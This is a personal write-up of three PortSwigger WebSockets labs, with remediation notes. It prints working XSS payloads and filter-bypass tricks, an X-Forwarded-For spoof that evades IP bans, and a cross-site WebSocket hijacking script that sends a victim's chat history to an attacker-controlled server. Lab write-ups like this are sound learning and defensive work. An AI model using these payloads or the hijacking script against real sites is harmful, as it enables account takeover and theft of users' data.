---
layout: default
title: "PortSwigger — WebSockets"
permalink: /write-ups/portswigger/websockets/
---

# PortSwigger — WebSockets

## Overview

This page documents my notes and write-ups from the **WebSockets** module of PortSwigger Web Security Academy.

A WebSocket is a persistent, full-duplex channel between browser and server: unlike HTTP's request-response cycle, either side can send messages at any time, which is what makes real-time features (live chat, notifications) practical. The detail that matters most for security is that the connection *begins as an HTTP request*, the **handshake**: a `GET` with `Upgrade: websocket`, `Connection: Upgrade`, and a `Sec-WebSocket-Key`. If the server accepts, it replies `101 Switching Protocols` and the connection "becomes" a WebSocket. From then on, messages (usually JSON) flow, not HTTP requests.

That design creates three distinct attack surfaces, one per lab:

- **The messages:** input sent over an established socket can carry injection payloads (XSS, SQLi) exactly like any other input channel, and client-side sanitisation is bypassable by editing the message on the wire.
- **The handshake:** it is an HTTP request, so it carries headers the server may trust (for example, an IP header used for rate-limiting or banning).
- **The connection itself:** the handshake carries cookies automatically, has no CSRF token, and is only protected cross-origin if the server validates the `Origin` header, the basis of cross-site WebSocket hijacking (CSWSH).

A recurring idea across the module: the browser does **not** impose the same cross-origin *read* restriction on WebSockets that it imposes on `fetch`. For `fetch`, cross-origin reading is blocked by default and the server opts in via CORS. For WebSockets, cross-origin connection and reading are allowed by default and the server must opt out by validating `Origin`. That inverted default is what makes CSWSH possible when the check is forgotten.

---

## Labs Covered and Main Technique

| # | Lab | Difficulty | Main Technique |
| --- | --- | --- | --- |
| 01 | Manipulating WebSocket messages to exploit vulnerabilities | Apprentice | XSS via intercepted WS message |
| 02 | Manipulating the WebSocket handshake to exploit vulnerabilities | Practitioner | Filter bypass + `X-Forwarded-For` IP spoof |
| 03 | Cross-site WebSocket hijacking | Practitioner | CSWSH chat-history exfiltration |

---

# Lab 01 — Manipulating WebSocket messages to exploit vulnerabilities

## Objective

The live chat uses WebSockets. Send a message that triggers an `alert()` popup in the support agent's browser.

## Methodology

A normal message appeared on the wire as JSON (`{"message":"..."}`). The chat form carried an `encode="true"` flag that the client-side JS reads to HTML-encode the message **before** sending, so a `<` typed into the chat arrived already escaped as `&lt;`. The sanitisation is on the sender, client-side.

Because the defense runs before the message leaves the browser, intercepting the message in Burp places me *after* the sanitisation. I edited the intercepted frame to inject the raw payload:

```
{"message":"<img src=1 onerror=alert(1)>"}
```

The server relayed it to the agent, whose browser rendered it as live HTML and fired the alert, solving the lab.

## Finding

A client-side-only sanitisation is bypassed by talking directly to the server, here by editing the WebSocket frame on the wire rather than typing into the UI. The WebSocket is just another channel where the sanitisation sat on one side only.

## Impact

Stored/relayed XSS against the support agent: any script runs in the agent's authenticated context (cookie theft, actions as the agent).

## Lesson Learned

Sanitise and encode on the server, on output, not only on the client before send. Two reusable points: `<` to `&lt;` is HTML entity encoding used as escaping, and a `<script>` inserted via `innerHTML` does **not** execute (an HTML5 rule, independent of timing), which is why the reliable vector is an event handler like `onerror` on an element that loads a resource and fails. A dynamically inserted `<script>` is inert, `onerror`/`onload` is the dependable trigger.

---

# Lab 02 — Manipulating the WebSocket handshake to exploit vulnerabilities

## Objective

The live chat has an aggressive but flawed XSS filter. Trigger an `alert()` in the support agent's browser.

## Methodology

There are two defenses. The first is the same client-side `htmlEncode` as Lab 01, bypassed by intercepting on the wire. The second is a **server-side XSS filter** that, on detecting an attack, drops the connection and **bans the IP**.

Before any of this worked I hit a connection problem worth recording: the chat returned only `--- Disconnected ---` and no WebSocket frames appeared. The handshake was being negotiated over **HTTP/2**, which breaks the classic `Upgrade` mechanism (WebSocket depends on HTTP/1.1. The `Connection`/`Upgrade` headers are not valid in HTTP/2), so the server answered `400 "Protocol error"`, which looks like a ban but is not. The fix was to **disable HTTP/2 in Burp** (Settings, Network, Connections) so the handshake went out as HTTP/1.1 and returned `101`.

With the connection working, I defeated the IP ban by adding `X-Forwarded-For: <arbitrary-ip>` to the **handshake** (Burp's Match and Replace adds it to every request, including the upgrade). The server trusts this header to identify the client, so a fresh IP is treated as a new, unbanned client.

Then I mapped the filter empirically, using the error message as an oracle (each blocked attempt burns the current spoofed IP, so I rotated it between tries):

- `<script>` blocked, and inert via `innerHTML` anyway.
- custom tags allowed, but inert (no resource load, so `onerror` never fires).
- `onerror=` (collapsed to the `=`) blocked as "Event handler".
- `onerror =` (whitespace before `=`) passed, the parser accepts whitespace between attribute name and `=`, but the filter's `onerror=` match does not.
- `alert` then blocked, but `alert` sits in the handler *value*, and attribute values decode HTML entities, so `&#97;lert(1)` reconstructs `alert` for the browser while the filter's `alert` match fails.

Final payload (delivered on the wire, with the handshake carrying `X-Forwarded-For`):

```
<image src=1 onerror =&#97;lert(1)>
```

`<image>` is parsed as an alias of `<img>`, so it loads a resource and fires `onerror`, while slipping a filter that targeted `img`.

## Finding

Three bypasses stacked, each defeating one filter rule: `<image>` for the tag, whitespace before `=` for the handler, and an HTML entity in the value for `alert`. The handshake is the pivot: the IP ban is enforced on a client-controlled header (`X-Forwarded-For`), so spoofing it resets the ban without changing the real network path.

## Impact

XSS against the support agent despite an "aggressive" server-side filter. The filter is a blocklist, and blocklists are bypassable by encoding and by equivalent constructs the list forgot.

## Lesson Learned

The operational lesson that cost the most time: **a WebSocket stuck on "Protocol error" in Burp means disable HTTP/2 first**, the handshake needs HTTP/1.1. On defense: never bind security decisions (bans) to a client-controlled header like `X-Forwarded-For`. Encode/escape output rather than blocklisting input, and entity encoding decodes in attribute *values*, not in tag or attribute *names*, so you can hide a handler's value but not the handler's name.

---

# Lab 03 — Cross-site WebSocket hijacking

## Objective

Use the exploit server to host a page that performs a CSWSH attack, exfiltrates the victim's chat history, and use it to access their account.

## Methodology

I inspected the handshake first: `GET /chat` with `Upgrade: websocket`, carrying only the `session` cookie (no CSRF token) and an `Origin` header, answered with `101 Switching Protocols`. Three CSWSH conditions held: the handshake carries the session cookie automatically, there is no unpredictable token, and the server does not validate `Origin`.

The last condition was proven by the exploitation itself: when my payload ran from the exploit server, the handshake went out with a *different* `Origin` (the exploit server's) and the server still accepted it and returned the history. If `Origin` were validated, the cross-origin handshake would have been refused.

The chat protocol (seen in the client JS) is: connect, send the string `READY`, and the server replies with the history over `onmessage`. The history is server-side state tied to the session, the client has no "history" function, it just asks with `READY`. My exploit replicates that and forwards each message to the exploit server, whose access log I then read:

```html
<script>
  var ws = new WebSocket('wss://LAB-ID.web-security-academy.net/chat');
  ws.onopen = function(){ ws.send('READY'); };
  ws.onmessage = function(event){
    fetch('https://EXPLOIT-SERVER.exploit-server.net/exfil?d=' + encodeURIComponent(event.data));
  };
</script>
```

The script runs in the victim's browser, so the handshake carries *their* cookie and the connection is authenticated as them. `encodeURIComponent` keeps the history intact in the exfiltration URL. Because the Academy firewall blocks arbitrary external systems, I exfiltrated to the exploit server (readable in its access log), no Burp Collaborator needed. The history contained carlos's credentials in cleartext, I logged in and solved the lab.

## Finding

CSWSH is, in effect, CSRF on the WebSocket handshake with one crucial addition: you can *read* the response. A classic CSRF only *triggers* an action because same-origin policy blocks reading the cross-origin response, a WebSocket is not under that read restriction, so the attacker reads the server's messages. That is why the goal here is data exfiltration, not just an action.

## Impact

Full account takeover via disclosure of the chat history. Chat history is a treasure: credentials, tokens, and PII said in conversation all persist server-side, and CSWSH hands the whole transcript to the attacker.

## Lesson Learned

Validate the `Origin` header on the WebSocket handshake and use unpredictable, per-session tokens in the handshake. The attacker's page only *hosts* the script, it runs in the victim's browser, which is why the victim's cookie is attached and why a forgotten `Origin` check is sufficient for takeover. Remember the inverted default: WebSockets allow cross-origin connection and reading unless the server opts out.

---

# General Takeaways

## Common Patterns Across Labs

The module separates cleanly into the three attack surfaces of a WebSocket, and each teaches a transferable idea.

The **messages** are just another input channel: client-side sanitisation is bypassed by editing the frame on the wire, exactly as client-side validation is bypassed by hitting the server directly in other modules. The **handshake** is an HTTP request in disguise, so every header-trust flaw from the HTTP world (here, trusting `X-Forwarded-For` for bans) applies to it, and so do protocol details like the HTTP/1.1 requirement for `Upgrade`. The **connection** inherits the cookie-based, token-less, origin-dependent trust model that makes CSWSH a read-capable cousin of CSRF.

The single most useful mental model is the **inverted cross-origin default**: `fetch` is closed by default and opened with CORS. A WebSocket is open by default and closed only by an explicit `Origin` check. Almost every CSWSH finding is a missing `Origin` validation.

## Testing Methodology

My general workflow for WebSocket testing:

1. Capture the handshake (HTTP history) and the messages (WebSockets history) in Burp. If the connection fails with "Protocol error" and no frames appear, disable HTTP/2 and retry.
2. Probe the messages for injection (XSS, SQLi) by editing frames on the wire, bypassing any client-side encoding.
3. Inspect where relayed messages are rendered (for example `innerHTML`) to choose a working vector (`onerror`/`onload`, not a dynamically inserted `<script>`).
4. Examine the handshake for trusted headers (IP, host, auth) that can be spoofed, and for the absence of an `Origin` check.
5. For CSWSH, host a page that opens a WebSocket to the target, drives the protocol (for example `READY`), and exfiltrates `onmessage` data to a server you control, deliver it to the victim so it runs with their cookie.

## Remediation Notes

- Validate the `Origin` header on the WebSocket handshake and reject unexpected origins.
- Use unpredictable, per-session CSRF tokens in the handshake so it cannot be forged cross-site.
- Encode and sanitise message content on the server, on output, never only client-side before sending.
- Do not trust client-controlled headers (`X-Forwarded-For`, `Host`) for security decisions such as rate-limiting or banning.
- Do not rely on input blocklists for XSS, they are bypassable by encoding and equivalent constructs.

---

# Final Reflection

WebSockets looked like a separate topic but turned out to be a lens on things already learned: input injection, client-side-only validation, header trust, and CSRF, all re-expressed over a persistent channel. The handshake being an ordinary HTTP request is the key that unlocks the module, it is where header trust and protocol quirks (HTTP/1.1 for `Upgrade`) live, and it is what carries the cookie that makes hijacking possible.

The hardest part was not conceptual but operational: the HTTP/2 "Protocol error" that masqueraded as a ban cost far more time than the actual exploitation, and the real diagnostic was reading the handshake's status code rather than guessing. The most transferable insight is the inverted cross-origin default, once you see that a WebSocket is open cross-origin unless the server closes it, CSWSH stops being a special trick and becomes the obvious consequence of a missing `Origin` check, and the chain into the SameSite-Strict sibling-domain CSRF lab falls out naturally.
